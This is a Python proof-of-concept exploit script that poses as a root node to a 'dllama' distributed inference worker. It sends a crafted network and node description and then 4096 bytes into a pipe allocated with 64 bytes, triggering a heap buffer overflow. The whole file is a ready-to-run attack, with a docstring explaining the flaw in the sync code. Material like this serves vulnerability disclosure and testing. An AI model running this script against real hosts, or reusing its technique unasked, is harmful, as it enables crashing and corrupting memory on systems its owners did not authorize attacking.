#!/usr/bin/env python3
"""Fake-root -> heap buffer overflow in dllama worker via node-sync pipe read.

The pipe is allocated with `sizeof(NnSize3D).nBytes` (64), but the sync step
computes the transfer size from the same struct's `x` field (1024 F32 -> 4096)
and reads 4096 attacker-controlled bytes straight from the root socket into
the 64-byte pipe allocation (NnNetworkNodeSynchronizer::sync -> syncWithRoot).
"""
import socket, struct, sys, time

ACK = 23571114
host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 19990
pipe_nbytes = int(sys.argv[3]) if len(sys.argv) > 3 else 64
overflow_len = int(sys.argv[4]) if len(sys.argv) > 4 else 4096

def s3d(ft=0, z=0, y=0, x=0, nbytes=0, length=0, nbytesXY=0):
    return struct.pack('<iIIIQQQ', ft, z, y, x, length, nbytes, nbytesXY)

def wstr(s):
    b = s.encode() + b'\0'
    return struct.pack('<I', len(b)) + b

def recv_exact(s, n):
    buf = b''
    while len(buf) < n:
        d = s.recv(n - len(buf))
        if not d: break
        buf += d
    return buf

s = socket.create_connection((host, port), timeout=10)
# serve: nSockets=1, nodeIndex=0
s.sendall(struct.pack('<II', 1, 0)); recv_exact(s, 4)
s.sendall(struct.pack('<I', ACK))
# readNet: nBatches=1, nNodes=2, nPipes=1 ; pipe0: x=1024 F32 but nBytes=64
s.sendall(struct.pack('<I', ACK))
s.sendall(struct.pack('<III', 1, 2, 1))
s.sendall(s3d(0, 1, 1, 1024, pipe_nbytes))
s.sendall(wstr('p0'))
s.sendall(struct.pack('<I', 0))
recv_exact(s, 4)
# readNode: nodeIndex=1, nBuffers=0, nSegments=1
s.sendall(struct.pack('<I', ACK))
s.sendall(struct.pack('<III', 1, 0, 1))
# segment: nSyncs=1, nOps=0 ; sync0: pipeIndex=0, syncType=SYNC_WITH_ROOT(0)
s.sendall(struct.pack('<II', 1, 0))
s.sendall(struct.pack('<II', 0, 0))
recv_exact(s, 4)
# no weights
s.sendall(struct.pack('<I', 0)); recv_exact(s, 4)
# control packet: batchSize=1 -> executor.forward() -> sync reads overflow_len bytes into pipe
s.sendall(struct.pack('<II', 0, 1))
time.sleep(0.2)
s.sendall(b'B' * overflow_len)
time.sleep(1.0)
s.close()
